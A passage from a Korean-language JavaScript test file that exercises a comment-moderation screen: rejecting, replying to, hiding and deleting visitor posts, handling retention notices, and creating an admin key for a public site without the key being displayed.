  await button(one, '올리지 않기').fire('click');
  await button(one, '확인하기 어려운 명령').fire('click');
  assert.deepEqual({ ...(await statusOf(DB, A)) }, { status: 'rejected', why: '확인하기 어려운 명령', reply: '' });
  await button(byText(view, '.voice-item', '두 번째'), '올리기').fire('click');
  assert.equal((await statusOf(DB, B)).status, 'shown');
  assert.equal($('tab-voices').textContent, '의견');

  await button(byText(view, '.voice-item', '두 번째'), '답글').fire('click');
  const box = byText(view, '.voice-item', '두 번째').querySelector('textarea');
  box.value = '고맙습니다.';
  await button(byText(view, '.voice-item', '두 번째'), '답글 저장').fire('click');
  assert.equal((await statusOf(DB, B)).reply, '고맙습니다.');
  await button(byText(view, '.voice-item', '두 번째'), '잠시 가리기').fire('click');
  await button(byText(view, '.voice-item', '두 번째'), '권리 침해 알림').fire('click');
  assert.equal((await statusOf(DB, B)).status, 'held');
  assert.equal(items()[0].querySelector('.voice-body').textContent, '두 번째 글입니다.', '가린 글이 맨 앞에 옵니다');
  await button(items()[0], '바로 지우기').fire('click');
  assert.equal(await statusOf(DB, B), null);

  // 두는 기간이 지난 글
  await addVoice(DB, { id: 'd'.repeat(16), status: 'rejected', body: '오래된 글입니다.' });
  await DB.prepare('UPDATE voices SET created_at = created_at - 20 * 86400 WHERE id = ?1').bind('d'.repeat(16)).run();
  await button(view, '다시 불러오기').fire('click');
  const old = byText(view, '.voice-item', '오래된 글');
  assert.ok(old.textContent.includes('날이 바뀌면 지워지니, 남기려면 오늘 다시 올려 주세요.') && !old.textContent.includes('그대로 두면'));

  // 스위치. 끄면 무엇이 사라지는지 사실대로 적습니다(누른 분의 수는 남습니다).
  assert.match(view.querySelectorAll('.switch').find((e) => e.textContent.includes('방문자 글 보이기')).textContent, /누른 분의 수는 그대로 보입니다/);
  const write = view.querySelectorAll('.switch').find((e) => e.textContent.includes('글 받기')).querySelector('input');
  assert.equal(write.checked, true);
  write.checked = false;
  await write.fire('change');
  assert.equal(await DB.prepare("SELECT v FROM settings WHERE k = 'write'").first('v'), 'off');
});

test('운영안내서의 "의견 검수"에 적은 단추와 스위치 이름이 화면에 그대로 있다', () => {
  const guide = fs.readFileSync(path.join(HERE, '..', '..', 'docs', '운영안내서.md'), 'utf8');
  const part = guide.slice(guide.indexOf('## 의견 검수'), guide.indexOf('## 매주'));
  const screen = fs.readFileSync(path.join(HERE, 'review.js'), 'utf8');
  const names = [...part.matchAll(/`([^`]+)`/g)].map((m) => m[1]).filter((n) => /^[가-힣 ]+$/.test(n) && n !== '의견');
  assert.ok(names.includes('방문자 글 보이기') && names.includes('글 받기') && names.includes('올리지 않기'), names.join(', '));
  for (const n of names) assert.ok(screen.includes(`'${n}'`), `화면에 없는 이름입니다: ${n}`);
});

test('화면: 공개 사이트를 고르면 관리 열쇠를 만들 수 있고, 열쇠 값은 화면에 오지 않는다', async (t) => {
  const f = fakeDesk(t);
  await addVoice(f.publicDb, { id: 'c'.repeat(16), body: '공개 사이트의 글입니다.' });
  const room = await openReviewRoom(t, { drafts: [sampleDraft()], voices: f.desk });
  const { $, button } = room;
  const view = $('view-voices');
  await $('tab-voices').fire('click');
  await until(() => view.querySelector('.detail-title'), '의견 탭');
  await button(view, '공개 사이트').fire('click');
  await until(() => view.textContent.includes('관리 열쇠가 아직 없습니다'), '공개 사이트로 바꾸기');
  await button(view, '관리 열쇠 만들기').fire('click');
  assert.equal(f.copied.length, 1);
  assert.ok(view.textContent.includes('사이트가 관리 열쇠를 받아들이지 않습니다'), '아직 Cloudflare 에 넣지 않았을 때');
  assert.ok($('notice').textContent.includes('ADMIN_KEY'));
  // Cloudflare 에 넣은 셈 칩니다.
  f.publicEnv.ADMIN_KEY = f.copied[0];
  await button(view, '다시 불러오기').fire('click');
  assert.equal(view.querySelector('.voice-body').textContent, '공개 사이트의 글입니다.');
  assert.equal(view.querySelector('.voice-item').querySelector('a').getAttribute('href'), `https://tools.example.kr/tool/${SLUG}/#voices`);
  await button(view, '열쇠 다시 복사').fire('click');
  assert.deepEqual(f.copied, [f.copied[0], f.copied[0]]);
  assert.ok(!room.document.root.textContent.includes(f.copied[0]));
});
